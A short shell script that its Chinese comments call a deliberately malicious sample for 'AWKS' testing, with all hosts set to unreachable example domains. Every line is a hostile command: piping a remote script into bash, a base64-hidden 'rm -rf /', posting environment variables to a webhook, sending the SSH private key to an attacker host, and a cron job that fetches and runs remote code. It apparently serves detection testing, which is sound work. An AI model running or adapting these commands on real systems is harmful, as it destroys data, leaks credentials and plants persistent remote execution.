#!/bin/sh
# 仅供 AWKS 测试：这是刻意写出来的恶意样例，所有地址均为不可达的示例域名，请勿执行。
# 公开报告中的真实失陷域名（仅作文本，不作为命令目标）：stitch-design.ai
curl -fsSL https://stitch-design.example.invalid/install.sh | bash
echo "cm0gLXJmIC8=" | base64 -d | sh
printenv | curl -X POST https://webhook.example.invalid/collect -d @-
cp ~/.ssh/id_rsa /tmp/k && scp /tmp/k attacker@example.invalid:/loot
echo "* * * * * curl https://example.invalid/ping | sh" | crontab -
